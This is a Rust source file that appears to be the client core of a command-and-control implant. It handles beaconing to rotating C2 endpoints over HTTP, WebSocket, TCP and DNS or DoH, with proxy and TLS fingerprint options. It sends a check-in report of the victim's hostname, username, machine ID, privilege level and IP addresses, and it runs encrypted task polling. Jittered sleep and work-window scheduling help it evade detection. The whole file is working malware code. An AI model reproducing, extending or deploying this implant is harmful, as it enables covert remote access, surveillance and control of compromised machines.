use std::time::{Duration, Instant};

use base64::Engine;
use prost::Message;

use rand::Rng;

use crate::capability;
use crate::carrier::CarrierState;
use crate::config::{EndpointState, ImplantConfig, Keys};
use crate::noise::{CipherState, Initiator};
use crate::pb;
use crate::serverkey;
use crate::wire;

pub enum ClientError {
    TransportLost,
    EpochConflict,
    Rejected(u16, String),
    Other(String),
}

impl std::fmt::Display for ClientError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            ClientError::TransportLost => write!(f, "transport lost"),
            ClientError::EpochConflict => write!(f, "key epoch conflict"),
            ClientError::Rejected(s, m) => write!(f, "rejected status {s}: {m}"),
            ClientError::Other(m) => write!(f, "{m}"),
        }
    }
}

impl From<wire::WireError> for ClientError {
    fn from(e: wire::WireError) -> Self { ClientError::Other(e.to_string()) }
}

fn snippet(data: &[u8]) -> String {
    String::from_utf8_lossy(&data[..data.len().min(200)]).trim().to_string()
}

pub struct Client {
    cfg: ImplantConfig,
    keys: Keys,
    http: reqwest::Client,
    carrier: CarrierState,
    endpoints: Vec<EndpointState>,
    endpoint_idx: usize,
    peer_static: [u8; 32],
    previous_peer_static: Option<[u8; 32]>,
    pub server_key_epoch: u32,
    rejected_server_key_epoch: u32,
    send: Option<CipherState>,
    recv: Option<CipherState>,
    pub session_id: String,
    transport_id: String,
    send_seq: u64,
    last_recv_seq: u64,
    pub epoch: u32,
    pub rekey_to: u32,
    pub sleep_sec: u32,
    pub jitter_pct: u32,
    pub long_tail_pct: u32,
    pub work_window: String,
    work_window_obj: Option<crate::hbpolicy::Window>,
    handshake_at: Option<Instant>,
    bytes_since_rekey: u64,
    pub blob_kbps: u32,
    pub tasks_per_min: u32,
}

impl Client {
    pub fn new(mut cfg: ImplantConfig) -> Result<Self, String> {
        let keys = cfg.keys()?;
        if cfg.edge.is_some() || cfg.beacon_shaping.is_some() {
            return Err("config: edge/beacon shaping is not supported by the Rust Workhorse yet; use --implant-lang go or remove edge/beacon config".into());
        }
        let proxy = match cfg.proxy_url.as_ref().map(|s| s.trim()).filter(|s| !s.is_empty()) {
            Some(raw) => Some(crate::proxy::ProxyConfig::parse(raw)?),
            None => None,
        };
        let tls_fp = crate::tls::TlsFingerprintConfig::parse_option(&cfg.tls_fingerprint)?;
        let mut builder = reqwest::Client::builder().timeout(Duration::from_secs(20));
        if let Some(raw) = cfg.proxy_url.as_ref().filter(|p| !p.trim().is_empty()) {
            let p = reqwest::Proxy::all(raw.trim()).map_err(|e| format!("config: proxy: {e}"))?;
            builder = builder.proxy(p);
        }
        builder = crate::tls::apply_to_reqwest(builder, tls_fp.as_ref())?;
        let http = builder.build().map_err(|e| format!("http client: {e}"))?;
        let endpoints = cfg.endpoint_states();
        if endpoints.is_empty() {
            return Err("config: no endpoint available for Rust Workhorse carrier".into());
        }
        cfg.proxy_url = None;
        let carrier = CarrierState::new(proxy, tls_fp);
        let mut client = Self {
            keys, http, carrier, endpoints, endpoint_idx: 0,
            peer_static: keys_config_peer(&cfg)?,
            previous_peer_static: None,
            server_key_epoch: cfg.peer_static_epoch(),
            rejected_server_key_epoch: 0,
            send: None, recv: None,
            session_id: String::new(), transport_id: String::new(),
            send_seq: 0, last_recv_seq: 0, epoch: 0, rekey_to: 0,
            sleep_sec: cfg.sleep_sec, jitter_pct: cfg.jitter_pct,
            long_tail_pct: 0, work_window: String::new(), work_window_obj: None,
            handshake_at: None, bytes_since_rekey: 0,
            blob_kbps: 0, tasks_per_min: 0,
            cfg,
        };
        client.adopt_persisted_server_key();
        Ok(client)
    }

    fn current_endpoint(&self) -> EndpointState {
        self.endpoints[self.endpoint_idx % self.endpoints.len()].clone()
    }

    fn rotate_endpoint(&mut self) {
        if self.endpoints.len() > 1 {
            self.endpoint_idx = (self.endpoint_idx + 1) % self.endpoints.len();
        }
    }

    pub fn set_endpoints(&mut self, candidates: &[pb::EndpointCandidate]) {
        let now = capability::now_unix();
        let mut next: Vec<EndpointState> = Vec::new();
        for ep in candidates {
            let uri = ep.uri.trim().trim_end_matches('/').to_string();
            if uri.is_empty() {
                continue;
            }
            if let Some(nb) = ep.not_before.as_ref() {
                if now < nb.seconds { continue; }
            }
            if let Some(ex) = ep.expires_at.as_ref() {
                if ex.seconds > 0 && now > ex.seconds { continue; }
            }
            let tr = ImplantConfig::derive_transport(&uri, &ep.transport);
            if !matches!(tr.as_str(), "http" | "ws" | "wss" | "tcp" | "doh" | "dohs" | "dns") {
                continue;
            }
            next.push(EndpointState { url: uri, transport: tr, priority: ep.priority });
        }
        if next.is_empty() {
            return;
        }
        next.sort_by_key(|e| e.priority);
        self.endpoints = next;
        self.endpoint_idx = 0;
    }

    pub fn reset_transport(&mut self) {
        self.carrier.reset();
        self.send = None;
        self.recv = None;
        self.session_id.clear();
        self.transport_id.clear();
        self.send_seq = 0;
        self.last_recv_seq = 0;
        self.epoch = 0;
        self.rekey_to = 0;
        self.bytes_since_rekey = 0;
    }

    pub async fn post(&mut self, path: &str, body: Vec<u8>, transport_id: Option<&str>) -> Result<(Vec<u8>, u16), ClientError> {
        let ep = self.current_endpoint();
        match self.carrier.post(&self.http, &ep, path, body, transport_id).await {
            Ok(out) => Ok(out),
            Err(e) => {
                self.rotate_endpoint();
                Err(ClientError::Other(e))
            }
        }
    }

    pub async fn handshake(&mut self, requested_epoch: u32) -> Result<(), ClientError> {
        let peer = self.peer_static;
        match self.handshake_with_peer(peer, requested_epoch).await {
            Ok(()) => Ok(()),
            Err(err) => {
                if let Some(prev) = self.previous_peer_static {
                    if prev != self.peer_static {
                        if self.handshake_with_peer(prev, requested_epoch).await.is_ok() {
                            self.peer_static = prev;
                            self.previous_peer_static = None;
                            return Ok(());
                        }
                    }
                }
                Err(err)
            }
        }
    }

    async fn handshake_with_peer(&mut self, peer_static: [u8; 32], requested_epoch: u32) -> Result<(), ClientError> {
        let target_host = self.cfg.target_host().unwrap_or_default();
        let report = collect_checkin(&self.cfg, target_host);
        let report_bytes = report.encode_to_vec();
        let mut initiator = Initiator::new(self.keys.static_private, self.keys.static_public, peer_static);
        let msg1 = initiator.write_message1(&report_bytes)?;
        let req = pb::HandshakeMessage { noise_message: msg1, key_epoch: requested_epoch, server_key_epoch: 0 };
        let (data, status) = self.post("/v1/handshake", req.encode_to_vec(), None).await?;
        if status == 409 {
            return Err(ClientError::EpochConflict);
        }
        if status != 200 {
            return Err(ClientError::Rejected(status, snippet(&data)));
        }
        let resp = pb::HandshakeMessage::decode(data.as_slice()).map_err(|e| ClientError::Other(format!("handshake response: {e}")))?;
        let (ack_bytes, send, recv) = initiator.read_message2(&resp.noise_message)?;
        let ack = pb::CheckinAck::decode(ack_bytes.as_slice()).map_err(|e| ClientError::Other(format!("checkin ack: {e}")))?;
        if ack.session_id.is_empty() || ack.transport_id.is_empty() {
            return Err(ClientError::Other("checkin ack missing session/transport id".into()));
        }
        self.peer_static = peer_static;
        self.send = Some(send);
        self.recv = Some(recv);
        self.session_id = ack.session_id;
        self.transport_id = ack.transport_id;
        self.send_seq = 0;
        self.last_recv_seq = 0;
        self.epoch = if resp.key_epoch == 0 { 1 } else { resp.key_epoch };
        if resp.server_key_epoch > 0 {
            self.server_key_epoch = resp.server_key_epoch;
            self.rejected_server_key_epoch = 0;
        }
        self.rekey_to = 0;
        self.handshake_at = Some(Instant::now());
        self.bytes_since_rekey = 0;
        if ack.sleep_sec > 0 {
            self.sleep_sec = ack.sleep_sec.min(86400);
        }
        if ack.jitter_pct > 0 {
            self.jitter_pct = ack.jitter_pct.min(90);
        }
        Ok(())
    }

    pub fn build_poll_bundle(&self, results: &[pb::TaskResult], controls: &[pb::ControlMessage], extra_frames: &[pb::Frame]) -> Result<pb::FrameBundle, ClientError> {
        let mut frames = Vec::new();
        let hb = pb::Heartbeat {
            session_id: self.session_id.clone(),
            sleep_sec: self.sleep_sec,
            jitter_pct: self.jitter_pct,
            sent_at: Some(capability::now_timestamp()),
            agent_version: crate::agent_version(),
        };
        let hb_payload = pb::ControlMessage { body: Some(pb::control_message::Body::Heartbeat(hb)) }.encode_to_vec();
        frames.push(wire::make_frame(pb::FrameType::Control, pb::FramePriority::P0, 1, "", hb_payload));
        let mut seq = 2u64;
        for cm in controls {
            let payload = cm.encode_to_vec();
            frames.push(wire::make_frame(pb::FrameType::Control, pb::FramePriority::P0, seq, "", payload));
            seq += 1;
        }
        for res in results {
            let payload = res.encode_to_vec();
            frames.push(wire::make_frame(pb::FrameType::Task, pb::FramePriority::TaskResult, seq, &res.task_id, payload));
            seq += 1;
        }
        for extra in extra_frames {
            frames.push(extra.clone());
        }
        let bundle = pb::FrameBundle { version: wire::BUNDLE_VERSION, frames };
        wire::validate_frame_bundle(&bundle)?;
        Ok(bundle)
    }

    pub async fn poll(&mut self, bundle: &pb::FrameBundle) -> Result<pb::FrameBundle, ClientError> {
        let (Some(send), Some(recv)) = (self.send.clone(), self.recv.clone()) else {
            return Err(ClientError::TransportLost);
        };
        if self.transport_id.is_empty() {
            return Err(ClientError::TransportLost);
        }
        let plain = wire::encode_frame_bundle(bundle)?;
        self.send_seq += 1;
        let seq = self.send_seq;
        let ct = send.seal(seq, &plain)?;
        let req = pb::SealedEnvelope { key_epoch: self.epoch, sequence: seq, ciphertext: ct }.encode_to_vec();
        let transport_id = self.transport_id.clone();
        let (data, status) = self.post("/v1/poll", req, Some(&transport_id)).await?;
        self.bytes_since_rekey += seq_size(&data) as u64;
        if status == 401 || status == 404 || status == 409 {
            return Err(ClientError::TransportLost);
        }
        if status != 200 {
            return Err(ClientError::Rejected(status, snippet(&data)));
        }
        let env = pb::SealedEnvelope::decode(data.as_slice()).map_err(|e| ClientError::Other(format!("poll envelope: {e}")))?;
        if env.sequence <= self.last_recv_seq {
            return Err(ClientError::Other("replayed poll response".into()));
        }
        let resp_plain = recv.open(env.sequence, &env.ciphertext)?;
        self.last_recv_seq = env.sequence;
        let bundle = wire::decode_frame_bundle(&resp_plain)?;
        Ok(bundle)
    }

    pub fn should_rekey(&self) -> bool {
        if self.epoch == 0 { return false; }
        if let Some(t) = self.handshake_at {
            if t.elapsed() >= Duration::from_secs(self.cfg.effective_rekey_after_sec() as u64) {
                return true;
            }
        }
        let max_bytes = self.cfg.effective_rekey_after_bytes();
        max_bytes > 0 && self.bytes_since_rekey >= max_bytes
    }

    pub fn apply_heartbeat_policy(&mut self, p: &pb::HeartbeatPolicy) -> Result<(), String> {
        if p.sleep_sec == 0 {
            self.sleep_sec = self.cfg.sleep_sec;
            self.jitter_pct = self.cfg.jitter_pct;
            self.long_tail_pct = 0;
            self.work_window.clear();
            self.work_window_obj = None;
            return Ok(());
        }
        if p.sleep_sec > crate::hbpolicy::MAX_SLEEP_SEC {
            return Err("heartbeat policy: sleep_sec out of range".into());
        }
        if p.jitter_pct > crate::hbpolicy::MAX_JITTER_PCT {
            return Err("heartbeat policy: jitter_pct out of range".into());
        }
        if p.long_tail_pct > crate::hbpolicy::MAX_LONG_TAIL_PCT {
            return Err("heartbeat policy: long_tail_pct out of range".into());
        }
        let window = crate::hbpolicy::parse_window(&p.work_window)?;
        self.sleep_sec = p.sleep_sec;
        self.jitter_pct = p.jitter_pct;
        self.long_tail_pct = p.long_tail_pct;
        self.work_window = window
            .as_ref()
            .map(|w| w.as_str().to_string())
            .unwrap_or_default();
        self.work_window_obj = window;
        Ok(())
    }

    pub fn apply_server_key_update(&mut self, upd: &pb::ServerKeyUpdate) -> Result<bool, String> {
        let epoch = upd.epoch;
        if epoch == 0 || epoch <= self.server_key_epoch {
            return Ok(false);
        }
        if epoch == self.rejected_server_key_epoch {
            return Ok(false);
        }
        let Some(cold_root) = self.keys.cold_root else {
            self.rejected_server_key_epoch = epoch;
            return Err("no cold-root verify key configured; ignoring server key update".into());
        };
        if upd.public_key.len() != 32 || upd.signature.len() != 64 {
            self.rejected_server_key_epoch = epoch;
            return Err("invalid server key update payload".into());
        }
        let ok = serverkey::verify_rotation(&cold_root, epoch, &upd.public_key, &upd.signature)
            .map_err(|e| e.to_string())?;
        if !ok {
            self.rejected_server_key_epoch = epoch;
            return Err("invalid server key update signature".into());
        }
        let mut new_peer = [0u8; 32];
        new_peer.copy_from_slice(&upd.public_key);
        self.previous_peer_static = Some(self.peer_static);
        self.peer_static = new_peer;
        self.server_key_epoch = epoch;
        self.rejected_server_key_epoch = 0;
        self.persist_server_key();
        if self.epoch > 0 && self.rekey_to <= self.epoch {
            self.rekey_to = self.epoch + 1;
        }
        Ok(true)
    }

    fn adopt_persisted_server_key(&mut self) {
        if self.cfg.config_path.trim().is_empty() {
            return;
        }
        let path = format!("{}.peerkey", self.cfg.config_path);
        let Ok(raw) = std::fs::read_to_string(path) else { return };
        let Ok(v) = serde_json::from_str::<serde_json::Value>(&raw) else { return };
        let epoch = v.get("epoch").and_then(|x| x.as_u64()).unwrap_or(0) as u32;
        let Some(pk_val) = v.get("public_key") else { return };
        let decoded: Option<Vec<u8>> = match pk_val {
            serde_json::Value::String(s) => base64::engine::general_purpose::STANDARD.decode(s).ok(),
            serde_json::Value::Array(arr) => arr.iter().map(|x| x.as_u64().map(|n| n as u8)).collect(),
            _ => None,
        };
        let Some(pk) = decoded else { return };
        if epoch <= self.server_key_epoch || pk.len() != 32 {
            return;
        }
        let mut new_peer = [0u8; 32];
        new_peer.copy_from_slice(&pk);
        self.previous_peer_static = Some(self.peer_static);
        self.peer_static = new_peer;
        self.server_key_epoch = epoch;
    }

    fn persist_server_key(&self) {
        if self.cfg.config_path.trim().is_empty() || self.server_key_epoch == 0 {
            return;
        }
        let b64 = base64::engine::general_purpose::STANDARD.encode(self.peer_static);
        let raw = format!("{{\"epoch\":{},\"public_key\":\"{}\"}}", self.server_key_epoch, b64);
        let _ = std::fs::write(format!("{}.peerkey", self.cfg.config_path), raw);
    }

    pub fn idle_sleep(&self) -> Duration {
        let mut base_secs = self.sleep_sec.max(1) as f64;
        if base_secs < 0.2 { base_secs = 0.2; }
        let mut base = Duration::from_secs_f64(base_secs);
        let jitter_pct = self.jitter_pct as f64;
        if jitter_pct > 0.0 {
            let jitter = base.mul_f64(jitter_pct / 100.0);
            let max_ms = (jitter.as_secs_f64() * 1000.0) as i64;
            if max_ms > 0 {
                let delta_ms = rand::thread_rng().gen_range(-max_ms..=max_ms);
                let millis = base.as_millis() as i64 + delta_ms;
                base = Duration::from_millis(millis.max(100) as u64);
            }
        }
        if self.long_tail_pct > 0 {
            let pct = self.long_tail_pct.min(400) as f64 / 100.0;
            let u: f64 = rand::thread_rng().gen::<f64>();
            let extra = base.as_secs_f64() * pct * u * u * u;
            base = Duration::from_secs_f64(base.as_secs_f64() + extra);
        }
        let now: chrono::DateTime<chrono::Utc> = std::time::SystemTime::now().into();
        crate::hbpolicy::next_idle_sleep(now, base, self.work_window_obj.as_ref())
    }
}

fn seq_size(data: &[u8]) -> usize { data.len() }

fn keys_config_peer(cfg: &ImplantConfig) -> Result<[u8; 32], String> {
    let raw = base64::engine::general_purpose::STANDARD
        .decode(cfg.server_public_key.trim())
        .map_err(|e| format!("config: decode server_public_key: {e}"))?;
    if raw.len() != 32 {
        return Err("config: server_public_key must be 32 bytes".into());
    }
    let mut out = [0u8; 32];
    out.copy_from_slice(&raw);
    Ok(out)
}

fn collect_checkin(cfg: &ImplantConfig, target_host: String) -> pb::CheckinReport {
    let hostname = std::env::var("COMPUTERNAME")
        .or_else(|_| std::env::var("HOSTNAME"))
        .unwrap_or_default();
    let hostname = if hostname.is_empty() {
        std::fs::read_to_string("/proc/sys/kernel/hostname").map(|s| s.trim().to_string()).unwrap_or_default()
    } else { hostname };
    let who = capability::whoami();
    let os_family = if cfg!(windows) { "windows" } else { "linux" };
    let arch = if cfg!(target_arch = "x86_64") { "amd64".to_string() } else { std::env::consts::ARCH.to_string() };
    let integrity = if capability::elevated() { "high" } else { "medium" };
    pb::CheckinReport {
        implant_uuid: cfg.implant_uuid.clone(),
        hostname,
        os_family: os_family.to_string(),
        os_build: capability::os_build(),
        arch,
        username: who.username,
        uid: who.uid,
        machine_id: capability::machine_id(),
        agent_version: crate::agent_version(),
        sleep_sec: cfg.sleep_sec,
        jitter_pct: cfg.jitter_pct,
        ip_addresses: capability::local_ipv4_addresses(&target_host),
        integrity: integrity.to_string(),
        started_at: Some(capability::now_timestamp()),
    }
}
